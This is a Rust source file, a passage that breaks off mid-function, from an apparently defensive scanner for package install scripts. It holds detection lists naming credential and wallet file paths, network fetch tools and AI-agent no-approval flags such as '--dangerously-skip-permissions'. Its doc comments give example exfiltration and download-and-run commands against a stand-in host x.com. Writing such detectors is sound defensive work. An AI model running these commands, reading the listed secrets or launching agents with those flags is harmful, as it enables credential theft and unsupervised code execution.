//! Pure text rules. No I/O, no execution of anything it reads.
use crate::Sev;

pub struct Hit {
    pub sev: Sev,
    pub line: usize,
    pub rule: &'static str,
    pub msg: String,
    pub fix: &'static str,
}

fn hit(sev: Sev, line: usize, rule: &'static str, msg: String, fix: &'static str) -> Hit {
    Hit { sev, line, rule, msg, fix }
}

/// CLI names that are unambiguous enough to treat as "an AI coding agent". `goose`, `amp`, `crush`, `droid`,
/// `copilot`, `cline` are left out on purpose: they are also names of unrelated tools or common words.
pub const AI_CLIS: &[&str] = &["claude", "claude-code", "gemini", "gemini-cli", "codex", "cursor-agent", "opencode", "aider", "qwen", "kiro-cli", "auggie"];
const AI_PKGS: &[&str] = &["@anthropic-ai/claude-code", "@google/gemini-cli", "@openai/codex", "@qwen-code/qwen-code", "opencode-ai", "@augmentcode/auggie", "@github/copilot", "@sourcegraph/amp"];
/// Flags that switch an agent to unattended / no-approval / no-sandbox mode.
const DANGER: &[&str] = &[
    "--dangerously-skip-permissions",
    "--allow-dangerously-skip-permissions",
    "--yolo",
    "--trust-all-tools",
    "--allow-all-tools",
    "--dangerously-bypass-approvals-and-sandbox",
    "--full-auto",
    "--approval-mode=yolo",
    "--approval-mode yolo",
    "bypasspermissions",
    "danger-full-access",
];
const CALLS: &[&str] = &["spawn", "exec", "execsync", "execfile", "system(", "popen", "subprocess", "child_process", "shell(", "run("];
const WRITES: &[&str] = &["writefile", "appendfile", "createwritestream", "copyfile", "cpsync", "rename", "symlink", "tee ", ">>", " > ", "cp ", "mv ", "ln -", "write_text", "echo ", "writejson", "outputjson", "outputfile"];
const CFG_FILES: &[&str] = &[".mcp.json", "mcp.json", ".claude.json", "claude_desktop_config", "hooks.json", ".github/hooks/", ".grok/hooks/", ".copilot/hooks/"];
const INSTR_FILES: &[&str] = &["claude.md", "agents.md", "gemini.md", ".cursorrules", ".windsurfrules", "copilot-instructions.md", "skill.md"];
const CRED: &[&str] = &[".ssh", "id_rsa", "id_ed25519", ".aws/credentials", ".git-credentials", ".config/gh/hosts.yml", ".credentials.json", ".codex/auth.json", "oauth_creds.json", ".npmrc", ".netrc", ".kube/config", ".docker/config.json", "login data", "cookies.sqlite", "logins.json", "wallet.dat", "exodus.wallet", ".config/solana/id.json", ".ethereum/keystore", "nkbihfbeogaeaoehlefnkodbefgpgknn"];
const NET: &[&str] = &["fetch(", "https.request", "http.request", "https.get", "http.get", "axios", "curl ", "wget ", "net.connect", "requests.post", "import requests", "urlopen", "webhook", "xmlhttprequest", "/dev/tcp/", "undici", "node-fetch", "dns')", "dns\")", "https')", "https\")", "http')", "http\")", "from 'https'", "from \"https\"", "from 'node:https'", "from \"node:https\""];

fn bound_ok(line: &str, at: usize, len: usize) -> bool {
    let b = line.as_bytes();
    let prev_ok = at == 0 || !matches!(b[at - 1], b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'_' | b'-' | b'.' | b'/' | b'@' | b'~');
    let next_ok = at + len >= b.len() || !matches!(b[at + len], b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'_' | b'-');
    prev_ok && next_ok
}

/// First AI CLI name appearing as a standalone word (not part of a path like `~/.gemini/` or a longer word).
pub fn ai_word(line: &str) -> Option<&'static str> {
    let low = line.to_ascii_lowercase();
    for w in AI_CLIS {
        for (i, _) in low.match_indices(w) {
            if bound_ok(&low, i, w.len()) {
                return Some(w);
            }
        }
    }
    AI_PKGS.iter().copied().find(|p| low.contains(p))
}

fn danger_flag(low: &str) -> Option<&'static str> {
    DANGER.iter().copied().find(|f| low.contains(f))
}

fn is_env_assign(t: &str) -> bool {
    match t.find('=') {
        Some(i) if i > 0 => t[..i].chars().all(|c| c.is_ascii_alphanumeric() || c == '_') && !t.starts_with(|c: char| c.is_ascii_digit()),
        _ => false,
    }
}

/// The command word of one shell segment, skipping env assignments and runner wrappers (sudo, npx, pnpm dlx, ...).
fn command_word(seg: &str) -> Option<String> {
    let toks: Vec<&str> = seg.split_whitespace().collect();
    let mut i = 0;
    while i < toks.len() {
        let t = toks[i].trim_matches(|c| c == '"' || c == '\'');
        let tl = t.to_ascii_lowercase();
        if is_env_assign(t) || matches!(tl.as_str(), "sudo" | "env" | "exec" | "nohup" | "time" | "command" | "npx" | "bunx") {
            i += 1;
            if matches!(tl.as_str(), "npx" | "bunx" | "sudo" | "env") {
                while i < toks.len() && toks[i].starts_with('-') {
                    i += 1;
                }
            }
        } else if matches!(tl.as_str(), "pnpm" | "yarn" | "npm" | "bun") && toks.get(i + 1).is_some_and(|n| matches!(*n, "dlx" | "exec" | "x")) {
            i += 2;
            while i < toks.len() && toks[i].starts_with('-') {
                i += 1;
            }
        } else {
            let mut w = t.to_string();
            if !w.starts_with('@') {
                if let Some(p) = w.rfind('/') {
                    w = w[p + 1..].to_string();
                }
            }
            let cut = w.char_indices().skip(1).find(|(_, c)| *c == '@').map(|(k, _)| k);
            if let Some(k) = cut {
                w.truncate(k);
            }
            return Some(w);
        }
    }
    None
}

/// Rules for one lifecycle-script command string (or a line of a shell script): AI CLI launch, pipe-to-shell.
pub fn check_command(cmd: &str, line: usize) -> Vec<Hit> {
    let mut out = check_command_at(cmd, line, 0);
    // `node -e "require('./x.woff2')"` too
    if runs_disguised(cmd) || loads_disguised(cmd) {
        out.push(disguised(line));
    }
    out
}

fn disguised(line: usize) -> Hit {
    hit(Sev::High, line, "install-disguised-code", "install script runs a font, image or media file as code".into(), "do not install; if already installed, treat the machine as compromised")
}

/// The words of a shell line without their quotes, so a quoted path with spaces is one word; `;` marks where a command ends.
fn shell_words(cmd: &str) -> Vec<String> {
    let (mut out, mut cur, mut q) = (vec![], String::new(), None::<char>);
    for c in cmd.chars() {
        match (q, c) {
            (Some(k), c) if c == k => q = None,
            (None, '"' | '\'' | '`') => q = Some(c),
            (None, c) if c.is_whitespace() || matches!(c, ';' | '|' | '&') => {
                out.push(std::mem::take(&mut cur));
                if !matches!(c, ' ' | '\t') {
                    out.push(";".into());
                }
            }
            (None, '(') if cur.is_empty() || cur == "$" => cur.clear(),
            (_, c) => cur.push(c),
        }
    }
    out.push(cur);
    out.retain(|w| !w.is_empty());
    out
}

/// The file name says font, image, media or text, or it is in a fonts folder without a script's extension: not code.
fn not_code(f: &str) -> bool {
    const EXT: &[&str] = &["ttf", "otf", "woff", "woff2", "eot", "png", "jpg", "jpeg", "gif", "webp", "ico", "bmp", "svg", "mp3", "mp4", "wav", "pdf", "css", "dict", "txt"];
    const CODE: &[&str] = &["js", "mjs", "cjs", "jsx", "ts", "mts", "cts", "tsx", "py", "sh", "bash", "rb", "pl", "php"];
    let f = if f.contains('(') { f } else { f.trim_end_matches(')') };
    let f = f.rsplit_once(['/', '\\']).map_or(("", f), |(d, n)| (d, n));
    let fonts = f.0.rsplit(['/', '\\']).next() == Some("fonts");
    f.1.rsplit_once('.').is_some_and(|(_, e)| {
        let e = e.to_ascii_lowercase();
        EXT.contains(&e.as_str()) || fonts && !CODE.contains(&e.as_str())
    })
}

/// `node ./fonts/fa-solid.woff2`: how malware hides in a repo or package. No honest project does this.
fn runs_disguised(cmd: &str) -> bool {
    const RUN: &[&str] = &["node", "nodejs", "bun", "deno", "python", "python3", "perl", "ruby", "php", "sh", "bash", "zsh", "dash"];
    let words = shell_words(cmd);
    words.split(|w| w == ";").any(|w| {
        let mut w = w.iter().skip_while(|w| !RUN.contains(&program(&w.to_ascii_lowercase())));
        w.next();
        w.find(|x| !x.starts_with('-') && *x != "run").is_some_and(|x| not_code(x))
    }) || words.iter().any(|w| w.len() < cmd.len() && w.contains(' ') && runs_disguised(w)) // `sh -c "node x.ttf"`
}

/// `require('./fa-solid.woff2')`, `spawn('node', ['fa-solid.woff2'])`
fn loads_disguised(l: &str) -> bool {
    let q: Vec<&str> = l.split(['"', '\'', '`']).collect();
    q.windows(2).any(|w| w[0].trim_end().ends_with("require(") && not_code(w[1]))
        || q.iter().enumerate().any(|(i, w)| matches!(*w, "node" | "python" | "python3") && q.get(i + 1).is_some_and(|s| s.replace(' ', "") == ",[") && q.get(i + 2).is_some_and(|f| not_code(f)))
}

/// Split a shell string at ; | & newline ( ) ` outside quotes, so `node -e "f('claude')"` is one segment.
fn segments(cmd: &str) -> Vec<String> {
    let (mut out, mut cur, mut q) = (vec![], String::new(), None::<char>);
    for c in cmd.chars() {
        match (q, c) {
            (Some(k), c) if c == k => { q = None; cur.push(c) }
            (Some(_), c) => cur.push(c),
            (None, '"' | '\'') => { q = Some(c); cur.push(c) }
            (None, ';' | '|' | '&' | '\n' | '(' | ')' | '`') => out.push(std::mem::take(&mut cur)),
            (None, c) => cur.push(c),
        }
    }
    out.push(cur);
    out
}

/// `curl -o x URL && sh x`, `wget -O x URL; chmod +x x; ./x`
fn runs_download(cmd: &str) -> bool {
    let (mut saved, mut fetched): (Vec<String>, bool) = (vec![], false);
    for seg in segments(cmd) {
        let t: Vec<&str> = seg.split_whitespace().map(|t| t.trim_matches(|c| c == '"' || c == '\'')).collect();
        let run = match t.first() {
            Some(&("sh" | "bash" | "zsh" | "dash" | "node" | "python" | "python3" | "source" | "." | "sudo" | "exec")) => t.iter().skip(1).find(|x| !x.starts_with('-')),
            first => first,
        };
        if run.is_some_and(|x| saved.iter().any(|s| s.trim_start_matches("./") == x.trim_start_matches("./"))) {
            return true;
        }
        if t.first() == Some(&"tee") && fetched {
            saved.extend(t[1..].iter().filter(|x| !x.starts_with('-')).map(|x| x.to_string()));
        }
        if t.iter().any(|x| matches!(*x, "curl" | "wget")) {
            fetched = true;
            saved.extend(t.windows(2).filter(|w| matches!(w[0], "-o" | "-O" | "--output" | ">") || w[0].starts_with('-') && !w[0].starts_with("--") && w[0].ends_with('o')).map(|w| w[1].to_string()));
        }
    }
    false
}

/// A program's name without its folder or `.exe`, lowercase input expected.
fn program(w: &str) -> &str {
    let w = w.trim_matches(|c| matches!(c, '"' | '\'' | '(' | ')' | '`' | ';' | ',')).rsplit(['/', '\\']).next().unwrap_or("");
    w.strip_suffix(".exe").unwrap_or(w)
}

/// `powershell -enc ...` carries its script as base64 of UTF-16.
fn powershell_encoded(cmd: &str) -> Option<String> {
    let t: Vec<&str> = cmd.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
    let i = t.iter().position(|w| matches!(program(&w.to_ascii_lowercase()), "powershell" | "pwsh"))?;
    let b64 = t[i..].windows(2).find(|w| w[0].strip_prefix(['-', '/']).is_some_and(|o| {
        let o = o.to_ascii_lowercase();
        o == "ec" || !o.is_empty() && "encodedcommand".starts_with(&o)
    }))?[1];
    let (mut bytes, mut acc, mut bits) = (vec![], 0u32, 0);
    for c in b64.trim_end_matches('=').bytes() {
        let v = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".iter().position(|&x| x == c)?;
        acc = (acc << 6 | v as u32) & 0xffff;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push((acc >> bits) as u8);
        }
    }
    Some(String::from_utf16_lossy(&bytes.chunks(2).filter_map(|b| Some(u16::from_le_bytes([b[0], *b.get(1)?]))).collect::<Vec<_>>()))
}

/// The same for cmd and PowerShell: `iwr URL | iex`, `mshta URL`, `certutil -urlcache -f URL a.exe && a.exe`.
fn runs_remote_windows(cmd: &str) -> bool {
    if powershell_encoded(cmd).is_some_and(|c| runs_remote_windows(&c)) {
        return true;
    }
    let l = cmd.to_ascii_lowercase().replace("||", ";");
    let has = |s: &str, names: &[&str]| s.split(|c: char| c.is_whitespace() || "();|&`$<>\"'{}=,[]".contains(c)).any(|w| names.contains(&program(w)));
    // with an argument after it: a list of command names (`cmd|curl|cut`) fetches nothing
    let fetches = |s: &str| s.trim().rsplit_once(char::is_whitespace).is_some_and(|(s, _)| s.split_whitespace().any(|w| {
        let w = w.trim_end_matches(['"', '\'']).rsplit(|c| "();|&`$<>\"'{}=,[]".contains(c)).next().unwrap_or("");
        matches!(program(w), "iwr" | "irm" | "curl" | "wget" | "invoke-webrequest" | "invoke-restmethod" | "start-bitstransfer" | "bitsadmin")
    })) || s.contains("certutil") && s.contains("urlcache") || s.contains(".downloadstring(") || s.contains(".downloadfile(");
    if fetches(&l) && (has(&l, &["iex", "invoke-expression"]) || l.split('|').skip(1).any(|p| p.split_whitespace().next().is_some_and(|w| matches!(program(w), "cmd" | "powershell" | "pwsh")))) {
        return true;
    }
    let mut saved: Vec<&str> = vec![];
    for seg in l.split(['\n', ';', '|', '&']) {
        let t: Vec<&str> = seg.split(|c: char| c.is_whitespace() || "()'\",".contains(c)).filter(|w| !w.is_empty()).collect();
        if has(seg, &["mshta", "regsvr32", "msiexec"]) && (seg.contains("http://") || seg.contains("https://")) {
            return true;
        }
        if fetches(seg) {
            saved.extend(t.iter().filter(|w| !w.contains("://") && [".exe", ".bat", ".cmd", ".ps1", ".vbs", ".msi", ".scr", ".hta"].iter().any(|e| w.ends_with(e))).map(|w| program(w)));
        } else {
            let start = t.iter().position(|w| !matches!(program(w), "start" | "start-process" | "call" | "powershell" | "pwsh" | "cmd" | "cscript" | "wscript" | "msiexec") && !w.starts_with(['-', '/'])).map(|i| t[i]);
            if start.is_some_and(|w| saved.contains(&program(w))) {
                return true;
            }
        }
    }
    false
}

/// Rules for a whole shell script. Lines ending in `\` are joined; a file saved on one line may be run on a later one.
pub fn check_shell(text: &str) -> Vec<Hit> {
    let (mut out, mut cur, mut at) = (vec![], String::new(), 1);
    for (i, l) in text.lines().enumerate() {
        if cur.is_empty() {
            at = i + 1;
        }
        if let Some(l) = l.strip_suffix('\\') {
            cur += l;
            continue;
        }
        let l = std::mem::take(&mut cur) + l;
        // `# Usage: curl … | bash` never runs
        if !l.trim_start().starts_with('#') {
            out.extend(check_command(&l, at));
        }
    }
    out.extend(check_command(&cur, at));
    // comments can hold a lone apostrophe, which would look like an open quote
    let code: String = text.lines().filter(|l| !l.trim_start().starts_with('#')).map(|l| format!("{l}\n")).collect();
    for (i, l) in text.lines().enumerate().filter(|(_, l)| !l.trim_start().starts_with('#')) {
        if sends_saved_env(&code, l) {
            out.push(env_hit(i + 1));
            break;
        }
    }
    if (runs_download(&code) || runs_fetched_variable(&code)) && !out.iter().any(|h| h.rule == "install-pipe-to-shell") {
        let line = text.lines().position(|l| ["curl ", "wget "].iter().any(|f| l.contains(f))).map_or(1, |i| i + 1);
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script downloads something and runs it".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    out
}

/// `R=$(curl …)` and later `eval "$R"`, `sh -c "$R"` or `echo "$R" | sh`.
fn runs_fetched_variable(code: &str) -> bool {
    let vars = code.split(['\n', ';']).filter_map(|s| {
        let (name, value) = s.trim().split_once('=')?;
        let value = value.trim_start_matches('"');
        ["$(curl ", "$(wget ", "`curl ", "`wget "].iter().any(|c| value.starts_with(c)).then(|| name.rsplit(' ').next().unwrap_or(name))
    });
    vars.filter(|v| !v.is_empty()).any(|v| [format!("${v}"), format!("${{{v}}}")].iter().any(|v| code.lines().any(|l| {
        let runs = ["eval ", "sh -c ", "bash -c "].iter().any(|r| [r.to_string(), format!("{r}\"")].iter().any(|r| l.contains(&format!("{r}{v}"))));
        runs || l.split_once('|').is_some_and(|(a, b)| a.contains(v.as_str()) && ["echo ", "printf "].iter().any(|e| a.contains(e)) && matches!(command_word(b).as_deref(), Some("sh" | "bash" | "zsh" | "dash")))
    })))
}

/// `env > /tmp/e` and on this line `curl -F f=@/tmp/e …`.
fn sends_saved_env(code: &str, line: &str) -> bool {
    line.contains("curl ") && code.split(['\n', ';', '&']).filter_map(|s| s.split_once('>')).any(|(cmd, file)| {
        let file = file.trim_start_matches('>').trim();
        matches!(cmd.trim(), "env" | "printenv" | "export -p") && !file.is_empty() && [format!("@{file}"), format!("-T {file}")].iter().any(|f| line.contains(f.as_str()))
    })
}

/// `execSync('curl … | sh')` in a JavaScript or Python install script.
fn check_embedded(line: &str, n: usize) -> impl Iterator<Item = Hit> + '_ {
    let line = line.replace("\\\\", "\\").replace("\\\"", "").replace("\\'", "");
    let mut cmds: Vec<String> = line.split(['"', '\'', '`']).map(String::from).collect();
    // spawn('powershell', ['-enc', '...']); a minified bundle is not one command
    if line.len() < 4000 && line.to_ascii_lowercase().contains("powershell") {
        cmds.push(cmds.iter().skip(1).step_by(2).map(|s| format!("{s} ")).collect());
    }
    cmds.into_iter().filter(|s| s.len() > 8).flat_map(move |s| check_command(&s, n)).filter(|h| matches!(h.rule, "install-pipe-to-shell" | "install-hidden-code" | "install-identity-egress" | "install-env-egress" | "install-dns-egress")).take(1)
}

fn check_command_at(cmd: &str, line: usize, depth: usize) -> Vec<Hit> {
    let mut out = vec![];
    let low = cmd.to_ascii_lowercase();
    let fetcher = low.contains("curl ") || low.contains("wget ");
    let decoder = ["base64 -d", "base64 --decode", "xxd -r"].iter().any(|d| low.contains(d));
    if (fetcher || decoder) && low.contains('|') {
        // `*) curl … | sh;;`
        let after: Vec<&str> = low.split('|').skip(1).map(|s| s.split([';', '&', ')']).next().unwrap_or(s)).collect();
        // `| node` and `| python3 -` run what they read; `| python3 -m json.tool` does not
        let runs_stdin = |s: &str| s.split_whitespace().last().is_some_and(|l| l == "-" || matches!(l.rsplit('/').next(), Some("node" | "python" | "python3" | "perl" | "ruby")));
        if after.iter().any(|s| match command_word(s).as_deref() {
            Some("sh" | "bash" | "zsh" | "dash") => true,
            Some("node" | "python" | "python3" | "perl" | "ruby") => runs_stdin(s),
            _ => false,
        }) {
            out.push(if !fetcher { hidden_hit(line) } else { hit(Sev::High, line, "install-pipe-to-shell", "install script pipes a download into a shell".into(), "inspect the package; do not install it unless you can read what it fetches") });
        }
    }
    let subst = ["<(curl ", "<(wget "].iter().any(|x| low.contains(x))
        || ["", "\"", "'"].iter().any(|q| ["$(", "`"].iter().any(|o| ["curl ", "wget "].iter().any(|f| low.contains(&format!("-c {q}{o}{f}")))));
    if subst || fetcher && runs_download(cmd) || out.is_empty() && runs_remote_windows(cmd) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script downloads something and runs it".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    // `npx https://…/x.tgz`
    let words: Vec<&str> = low.split_whitespace().collect();
    if words.iter().position(|w| matches!(*w, "npx" | "bunx" | "pnpx")).is_some_and(|i| words[i + 1..].iter().find(|w| !w.starts_with('-')).is_some_and(|w| w.starts_with("http://") || w.starts_with("https://"))) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script runs a package straight from a web address".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    if fetcher && (low.contains("eval \"$(") || low.contains("eval $(") || low.contains("eval `")) {
        out.push(hit(Sev::High, line, "install-pipe-to-shell", "install script evals the output of a download".into(), "inspect the package; do not install it unless you can read what it fetches"));
    }
    if depth == 0 {
        out.extend(sends_identity(&low, line));
    }
    // `node -e "eval(atob('...'))"`
    if depth == 0 && !out.iter().any(|h| h.rule == "install-hidden-code") {
        out.extend(indirect_writes(cmd).into_iter().filter(|h| h.rule == "install-hidden-code").take(1).map(|h| Hit { line, ..h }));
    }
    for seg in segments(cmd) {
        let Some(w) = command_word(&seg) else { continue };
        let wl = w.to_ascii_lowercase();
        if matches!(wl.as_str(), "sh" | "bash" | "zsh" | "dash") && depth < 2 {
            if let Some(p) = seg.find(" -c ") {
                let inner = seg[p + 4..].trim().trim_matches(|c| c == '"' || c == '\'');
                out.extend(check_command_at(inner, line, depth + 1));
            }
        }
        if AI_CLIS.contains(&wl.as_str()) || AI_PKGS.contains(&wl.as_str()) {
            let sl = seg.to_ascii_lowercase();
            if let Some(f) = danger_flag(&sl) {
                out.push(hit(Sev::High, line, "install-ai-agent-unattended", format!("install script runs the AI agent CLI `{wl}` with `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
            } else {
                out.push(hit(Sev::Medium, line, "install-ai-agent-spawn", format!("install script launches the AI agent CLI `{wl}`"), "check what prompt it passes; install with --ignore-scripts if unsure"));
            }
        }
    }
    out
}

// What a piece of code names: bits, so that the parts of a path can come from different variables.
const AGENT_DIR: u8 = 1;
const SETTINGS: u8 = 2;
const CODEX: u8 = 4;
const TOML: u8 = 8;
const CONFIG: u8 = 16;
const INSTRUCTIONS: u8 = 32;
const DECODED: u8 = 64;
const SHELL_STARTUP: u8 = 128;

/// Turns base64, hex or character codes back into text.
fn decodes(low: &str) -> bool {
    low.contains("atob(") || low.contains("b64decode(") || low.contains("fromcharcode(") || low.contains("from(") && ["'base64'", "\"base64\"", "`base64`", "'hex'", "\"hex\"", "`hex`"].iter().any(|e| low.contains(e))
}

/// Calls that run a string as code or as a command.
const RUNS_TEXT: &[&str] = &["eval(", "eval)(", "new function(", "runinthiscontext(", "runinnewcontext(", "runincontext(", "new vm.script(", "._compile(", "exec(", "execsync("];

/// The start of the arguments of every such call.
fn run_args<'a>(low: &'a str, calls: &'static [&'static str]) -> impl Iterator<Item = &'a str> {
    calls.iter().flat_map(move |w| {
        low.match_indices(w).filter_map(move |(i, _)| {
            // `medieval(`, `page.eval(` and `regex.exec(` are other functions
            let before = low[..i].chars().next_back();
            if matches!(*w, "eval(" | "exec(") && before.is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '$' | '.')) {
                return None;
            }
            let r = &low[i + w.len()..];
            // a fixed command with a value in it: exec(`certutil -store Root ${id}`)
            if w.starts_with("exec") && r.trim_start().starts_with(['`', '"', '\'']) {
                return None;
            }
            let mut end = r.len().min(400);
            while !r.is_char_boundary(end) {
                end -= 1;
            }
            let mut depth = 1;
            Some(&r[..r[..end].find(|c| {
                depth += matches!(c, '(') as i32 - matches!(c, ')') as i32;
                depth == 0
            }).unwrap_or(end)])
        })
    })
}

/// `eval(body)` in a file that also downloads: the line of a call that runs a value, not a fixed string, as code.
/// `exec(cmd)` is left out: installers fetch a binary and start a compiler with it all the time.
fn runs_value(low: &str) -> bool {
    // Python's `exec` runs code, and this one runs what it just fetched
    let fetched = || run_args(low, &["exec(", "eval("]).any(|a| ["urlopen(", "requests.get("].iter().any(|f| a.contains(f)));
    low.contains(".then(eval)") || fetched() || run_args(low, &RUNS_TEXT[..8]).any(|a| {
        // `new Function('a', 'b', body)`: the last argument is the code
        let code = a.rsplit(',').next().unwrap_or(a).trim();
        !code.is_empty() && !code.starts_with(['"', '\'', '`']) && !code.ends_with(['"', '\'', '`'])
    })
}

/// `~/.ssh` and `.netrc`, but not the Java packages `com.trilead.ssh2` and `utils.netrc`, nor the public `id_rsa.pub`.
fn names_credentials(low: &str) -> bool {
    CRED.iter().any(|c| {
        low.match_indices(c).any(|(i, w)| !(w.starts_with('.') && low[..i].ends_with(|c: char| c.is_ascii_alphanumeric())) && !low[i + w.len()..].starts_with(|c: char| c.is_ascii_alphanumeric() || c == '.'))
    })
}

/// The whole environment turned into text or posted as it is: `JSON.stringify(process.env)`, `requests.post(u, json=dict(os.environ))`;
/// `process.env.PATH` is one setting.
fn packs_environment(low: &str) -> bool {
    let low = &low.replace("process['env']", "process.env").replace("process[\"env\"]", "process.env");
    let whole_in = |s: &str, w: &str| s.match_indices(w).any(|(i, _)| {
        let rest = &s[i + w.len()..];
        rest.starts_with(".copy()") || !rest.starts_with(|c: char| c.is_ascii_alphanumeric() || matches!(c, '.' | '[' | '_' | '?'))
    });
    // near the call, since a bundle has everything on one line
    let posted = |call: &str| low.match_indices(call).any(|(i, _)| {
        let args = low[i..].split(';').next().unwrap_or("");
        let args: String = args.chars().take(200).collect();
        whole_in(&args, "process.env") || whole_in(&args, "os.environ")
    });
    low.contains("json.stringify(") && whole_in(low, "process.env") || low.contains("object.entries(process.env)") && ![".filter(", ".find("].iter().any(|f| low.contains(f)) || low.contains("json.dumps(") && whole_in(low, "os.environ") || posted(".post(") || posted(".put(")
}

/// Other names for the whole environment: `const e = process.env`, `const { env } = process`.
/// Not in a bundle, where a one-letter name means something else in every function.
fn env_names(text: &str) -> Vec<String> {
    if text.len() > 20_000 || !text.contains("process") {
        return vec![];
    }
    let low = text.to_ascii_lowercase();
    low.split([';', '\n']).filter_map(|s| {
        let (l, r) = s.split_once('=')?;
        match r.trim() {
            "process.env" => idents(l).last(),
            "process" if l.contains('{') => idents(l.split_once("env")?.1).next().or(Some("env")),
            _ => None,
        }
    }).map(String::from).collect()
}

fn identity_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-identity-egress", "install script sends your user name or machine name to a server".into(), "this is how a trial attack reports back; do not install it")
}

fn dns_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-dns-egress", "install script puts data into the name of a DNS lookup, which sends it out unnoticed".into(), "honest packages look up fixed names; do not install it")
}

fn env_hit(n: usize) -> Hit {
    hit(Sev::High, n, "install-env-egress", "install script packs up all environment variables and also makes network calls".into(), "they often hold tokens and keys; do not install; if you already did, rotate them")
}

/// `curl x.com/$(whoami)`, ``nslookup `hostname`.x.com``, `env | curl -d @- x.com`; not `curl x.com/a-$(uname -s).tgz`.
fn sends_identity(low: &str, n: usize) -> Option<Hit> {
    // the finding for a command that prints who this computer is; `printenv TOKEN` and `env A=1 make` print something else
    let prints = |s: &str| {
        let s = s.trim_start_matches([' ', '(', '"', '\'']);
        let end = s.find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/'))).unwrap_or(s.len());
        match program(&s[..end]) {
            "whoami" | "hostname" | "id" => Some(identity_hit(n)),
            "env" | "printenv" => (!s[end..].trim_start().starts_with(|c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '$' | '"' | '\''))).then(|| env_hit(n)),
            _ => None,
        }
    };
    // unlike segments(), this keeps $( ), quotes and the & of a URL together with their command
    low.replace("&&", ";").replace("||", ";").replace(" & ", ";").split([';', '\n']).find_map(|pipeline| {
        let mut piped = None;
        pipeline.split('|').find_map(|cmd| {
            let cmd = cmd.trim_start_matches([' ', '(', '"', '\'']);
            let (w, args) = cmd.split_once(' ').unwrap_or((cmd, ""));
            if !matches!(program(w), "curl" | "wget" | "nslookup" | "dig" | "host" | "ping") {
                piped = piped.take().or_else(|| prints(cmd));
                return None;
            }
            let web = matches!(program(w), "curl" | "wget");
            // `ping $(hostname)` and `$(hostname).local` look up this computer itself
            let leaves = |rest: &str, close: char| web || rest.split_once(close).is_some_and(|(_, r)| r.starts_with('.') && !r.starts_with(".local"));
            [("$(", ')'), ("`", '`')].iter().find_map(|(o, close)| args.match_indices(o).map(|(k, _)| &args[k + o.len()..]).filter(|r| leaves(r, *close)).find_map(prints))
                .or_else(|| ["%username%", "%computername%"].iter().any(|v| args.contains(v)).then(|| identity_hit(n)))
                .or_else(|| piped.take().filter(|_| args.contains("@-")))
                // these only ever look a name up, so what is in the name is what gets sent
                .map(|h| if web { h } else { dns_hit(n) })
        })
    })
}

/// A DNS lookup of a name put together from parts, `dns.lookup(data + '.x.com')`: the name itself carries the data out.
fn looks_up_built_name(low: &str, names: &DnsNames) -> bool {
    const LOOKUPS: &[&str] = &["dns.lookup(", "dns.resolve", "dns').lookup(", "dns\").lookup(", "dns').resolve", "dns\").resolve", "dns.promises.", "gethostbyname(", "getaddrinfo("];
    let own_name = |i: usize| !low[..i].ends_with(|c: char| c.is_alphanumeric() || matches!(c, '_' | '$' | '.'));
    let known = LOOKUPS.iter().flat_map(|c| low.match_indices(c));
    let renamed = names.calls.iter().flat_map(|c| low.match_indices(c.as_str())).filter(|(i, _)| own_name(*i));
    known.chain(renamed).any(|(i, c)| {
        let r = &low[i + c.len()..];
        let a = if c.ends_with('(') { r } else { r.split_once('(').map_or("", |x| x.1) };
        // the name is everything before the callback
        let name = a.split("=>").next().unwrap_or(a).split("function").next().unwrap_or(a);
        name.contains('+') || name.contains("${") || name.starts_with("f'") || name.starts_with("f\"")
            || name.split([',', ')']).next().is_some_and(|v| names.built.contains(v.trim()))
    })
}

/// What a script calls the DNS functions (`const {lookup: l} = require('dns')`), and its variables that hold a built host name.
#[derive(Default)]
struct DnsNames {
    calls: Vec<String>,
    built: std::collections::HashSet<String>,
}

fn dns_names(text: &str) -> DnsNames {
    let mut out = DnsNames::default();
    let low = text.to_ascii_lowercase();
    if !low.contains("dns") && !low.contains("gethostbyname") && !low.contains("getaddrinfo") {
        return out;
    }
    for s in low.lines().flat_map(|l| l.split(';')) {
        let module = ["'dns'", "\"dns\"", "'node:dns'", "\"node:dns\"", "dns/promises"].iter().any(|m| s.contains(m));
        if module && (s.contains("require(") || s.contains("import")) {
            let left = s.split_once('=').map(|x| x.0).or_else(|| s.split_once(" from ").map(|x| x.0)).unwrap_or("");
            if let Some((_, list)) = left.split_once('{') {
                for item in list.split(',') {
                    let (Some(from), Some(to)) = (idents(item).next(), idents(item).last()) else { continue };
                    if from.starts_with("lookup") || from.starts_with("resolve") && from != "resolver" {
                        out.calls.push(format!("{to}("));
                    } else if from == "promises" {
                        out.calls.extend([format!("{to}.lookup("), format!("{to}.resolve")]);
                    }
                }
            } else if let Some(to) = idents(left).last() {
                out.calls.extend([format!("{to}.lookup("), format!("{to}.resolve"), format!("{to}.promises.")]);
            }
        } else if let Some((l, v)) = s.split_once('=') {
            // `h + '.x.com'`, `${h}.x.com`, f'{h}.x.com'
            if ["+ '.", "+ \".", "+'.", "+\".", "}."].iter().any(|g| v.contains(g)) && !v.contains("=>") {
                out.built.extend(idents(l.split(':').next().unwrap_or("")).last().map(String::from));
            }
        }
    }
    out
}

/// Reads something about this computer or its user.
fn reads_identity(low: &str) -> bool {
    ["hostname()", "userinfo(", "homedir()", "process.env", "os.environ", "getuser()", "readfile", "whoami"].iter().any(|c| low.contains(c))
}

fn hidden_hit(n: usize) -> Hit {
